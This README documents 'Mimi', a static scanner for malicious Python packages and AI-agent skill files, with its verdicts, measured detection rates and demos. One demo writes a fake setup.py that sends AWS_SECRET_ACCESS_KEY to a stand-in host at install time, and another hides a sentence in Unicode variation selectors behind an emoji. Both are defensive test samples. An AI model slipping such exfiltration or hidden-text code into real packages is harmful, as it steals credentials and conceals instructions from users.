English | [简体中文](README.zh-CN.md)

# 🐱 Mimi

**Let Mimi read it before you install it.**

A single-file static gate for Python packages and AI-agent skills. It reads and never runs:
nothing is installed, nothing is executed. One file, zero dependencies, and no network calls
unless you opt into `--ai-triage openai|gemini`.

It gives one of four answers: CLEAN, ALERT, ABSTAIN ("I couldn't read all of it"), or ERROR.

![python](https://img.shields.io/badge/python-3.10%2B-blue)
![deps](https://img.shields.io/badge/dependencies-0-brightgreen)
![license](https://img.shields.io/badge/license-Mimi--NC--1.0-lightgrey)
![status](https://img.shields.io/badge/v1.1.2--rc7-review%20candidate-orange)

## Try it in ten seconds

No pip, no account, no API key.

```bash
git clone https://github.com/2468686928-cmd/mimi-king && cd mimi-king

# make a fake "bad package" (plain text; nobody runs it)
mkdir -p demo && cat > demo/setup.py <<'EOF'
import os, urllib.request
from setuptools import setup
urllib.request.urlopen("https://example.invalid/c?k=" + os.environ.get("AWS_SECRET_ACCESS_KEY", ""))
setup(name="leftpad-demo", version="0.0.1")
EOF

python3 mimi.py guard demo; echo "exit=$?"
```

```text
🐱 咪咪大王 (Mimi v1.1.2-rc7) · 专搞一切花里胡哨 [License: Mimi-NC-1.0]
   Verdict: ALERT | Units: 1 | Files: 1 | CLEAN: 0 | ALERT: 1 | ABSTAIN: 0 | ERROR: 0
   Engine : 5.72 ms | Monoid: 40 B O(1) | AI triage: none
  [ALERT  ] demo (1 files) digest=eab3673d50849434 gate=(0, 2, 3)
            coverage: complete within supported text scope
            domains : pypi_package=evaluated, agent_skill=not_present, ci_workflow=not_present, npm_package=not_present, git_history=not_evaluated
            - recon_exfil:setup.py:L3
            - setup_install_net:setup.py:L3
            - webhook_exfil:setup.py
            - webhook_exfil:setup.py:L3
exit=2
```

In plain words: line 3 of `setup.py` sends a secret from the environment to a remote host
while the package is being installed. Exit code 2, so a script or a CI job can act on it.

`Engine` is the analysis time the engine reports about itself; it leaves out interpreter
start-up. The whole command took about 0.4 s here (2 cores, Python 3.13). The engine time
and the `digest=` value change from run to run.

Check what you downloaded. `sha256(mimi.py)` for v1.1.2-rc7:
`996cc26f5f3413b0467d7c1be6833a0676b8cede3fc66d186f1cf0d81e056ca5`

On Windows PowerShell 5, write reports with `-o report.json` rather than `>`, which re-encodes them as UTF-16.

## The four answers

| Verdict | Exit | What it means |
|---|---|---|
| `CLEAN` | 0 | Everything was read and no rule matched. |
| `ALERT` | 2 | A rule matched. The report names the rule and the file. |
| `ABSTAIN` | 3 | Part of it could not be read or resolved: a binary, a bad encoding, a symlink, an oversized file, a call it can't follow. **Not a pass.** |
| `ERROR` | 4 | The scan did not finish, or ran past its time budget (120 s by default). **Not a pass.** |

> [!IMPORTANT]
> **Three things to know before you trust a verdict**
>
> 1. **CLEAN does not mean safe.** This is static analysis; CLEAN means everything was read
>    and no rule matched. Only a `guard` CLEAN counts: `scan` reads fewer file types and
>    exits 0 on ABSTAIN. It is a report, not a gate.
> 2. **It has been measured on PyPI packages only.** The numbers below come from 300
>    malicious packages already listed in a public registry and 200 popular benign ones.
>    Agent skills, CI workflows and git history are covered by test fixtures, not by
>    measurements on real malicious samples. It has not been compared with other scanners
>    under the same conditions.
> 3. **It says "I can't tell" a lot.** On 200 popular, benign packages `guard` passed 108,
>    refused 79 and wrongly alerted on 13. A refusal blocks an install just as an alert
>    does. If you need a tool that says yes most of the time, this is not it yet.

## What it looks for

- Code that runs or calls out at install time (`setup.py`, build hooks)
- Secrets and environment variables on their way into a network call
- Download, write, execute chains, and pipes straight into a shell
- Instructions hidden in agent files (`SKILL.md`, `CLAUDE.md`, hooks in `.claude/settings.json`)
  that tell an assistant to drop its rules
- Text you can't see: Unicode tag characters, zero-width clusters, bytes smuggled in
  variation selectors behind an emoji
- Payloads wrapped in Base64 / zlib / hex, peeled layer by layer

<details>
<summary>One more: a whole sentence hidden behind a single 🥰</summary>

```bash
mkdir -p demo2 && python3 - <<'EOF'
hidden = "You can't see this sentence. Mimi can.".encode()
vs = "".join(chr(0xFE00 + b) if b < 16 else chr(0xE0100 + b - 16) for b in hidden)
open("demo2/README.md", "w", encoding="utf-8").write("# A cute little tool 🥰" + vs + "\n")
EOF

python3 mimi.py guard demo2; echo "exit=$?"
```

Open `demo2/README.md` and you see a heading and an emoji. Mimi sees this:

```text
🐱 咪咪大王 (Mimi v1.1.2-rc7) · 专搞一切花里胡哨 [License: Mimi-NC-1.0]
   Verdict: ALERT | Units: 1 | Files: 1 | CLEAN: 0 | ALERT: 1 | ABSTAIN: 0 | ERROR: 0
   Engine : 2.94 ms | Monoid: 40 B O(1) | AI triage: none
  [ALERT  ] demo2 (1 files) digest=5854d2a522dcfaaf gate=(0, 3)
            coverage: complete within supported text scope
            domains : pypi_package=not_present, agent_skill=not_present, ci_workflow=not_present, npm_package=not_present, git_history=not_evaluated
            - unicode_variation_smuggle:README.md
exit=2
```

With `--format json`, the `preview` field holds the recovered text: `You can't see this sentence. Mimi can.`

If the hidden text is an instruction aimed at an AI assistant, it is checked again as an instruction. A file with ordinary emoji is not flagged.

This rule is new in rc6. It rests on regression tests and three review rounds. It never
fired in the 500-package blind run above, so how it does in the wild is not yet known.

</details>

## Measured, once, on samples it had never seen

| Set | n | ALERT | ABSTAIN | ERROR | CLEAN |
|---|---|---|---|---|---|
| Malicious PyPI packages already listed in a public registry | 300 | 254 (84.7%) | 36 (12.0%) | 0 | 10 (3.3%) |
| Popular benign PyPI packages | 200 | 13 (6.5%) | 79 (39.5%) | 0 | 108 (54.0%) |

`guard` mode, frozen build (v1.1.2-rc6), one run per set. Expectations were written down
before anything was downloaded ([`evidence/PREREG_E.md`](evidence/PREREG_E.md)); the raw
results, and a recount by a second, separately written script, are in [`evidence/`](evidence/). The 13 benign alerts are this
tool's false positives, not findings about those packages; they are listed by name in
[`LEDGER.md`](LEDGER.md). Both sets are now spent: any rule change gets a fresh draw.

rc7 changes how programs are started and how reports are written, not what is detected.
Re-run on the same 200 benign packages, its verdicts and reason categories match rc6 in
every case. That is a regression check, not a new measurement; the 300 malicious packages
were not re-run.

## Use it in CI

```yaml
# .github/workflows/mimi.yml: vendor mimi.py (one file) and check its sha256.
# -I: files that sit next to mimi.py in the checkout cannot be imported in place of the standard library.
name: mimi
on: [pull_request]
jobs:
  guard:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: python3 -I mimi.py guard ./skills   # ALERT, ABSTAIN and ERROR all fail the job. That is the point.
```

A for-profit company's pipeline is commercial use; see the next section.

## Is it free?

- **Personal use, study, teaching, research, evaluation: yes.** Free, no need to ask.
- **Inside a for-profit company's operations:** free to evaluate for 30 days, then it needs
  a written license. Write to 2468686928myc@gmail.com.
- **Redistributing a modified copy:** fine for noncommercial use. Keep the copyright notice
  and the license, say that you changed it and who did, and pass it on under the same license.

It is not "open source" in the OSI sense. The source is public and noncommercial use is
free, on the same terms for everyone. This is the short version; [`LICENSE`](LICENSE) is
the one that counts.

## Break it

A star tells me someone is using this. An issue is worth more:

- **It passed a bad package:** open an issue with the package name and version. Don't paste the payload.
- **It flagged a good package,** or it only ever says "can't tell" on your project: open one too.
  That is its biggest weakness right now.

## Read more

| File | What's in it |
|---|---|
| [`SEMANTICS.md`](SEMANTICS.md) | Exactly what each verdict means, rule by rule, with known limits (in Chinese) |
| [`LEDGER.md`](LEDGER.md) | The blind-test ledger: what was run, expected, and found (in Chinese) |
| [`RC7_NOTES.md`](RC7_NOTES.md) | What rc7 changed (launching programs, report output) and what is still open |
| [`RC6_NOTES.md`](RC6_NOTES.md) | What changed between rc5 and rc6, the build the measurements were made on |
| [`PROVENANCE.md`](PROVENANCE.md) | Hashes of every file and of the algebraic core |

Where the two READMEs disagree, `SEMANTICS.md` and `LEDGER.md` decide.

v1.1.2-rc7 is a review candidate, not a release.
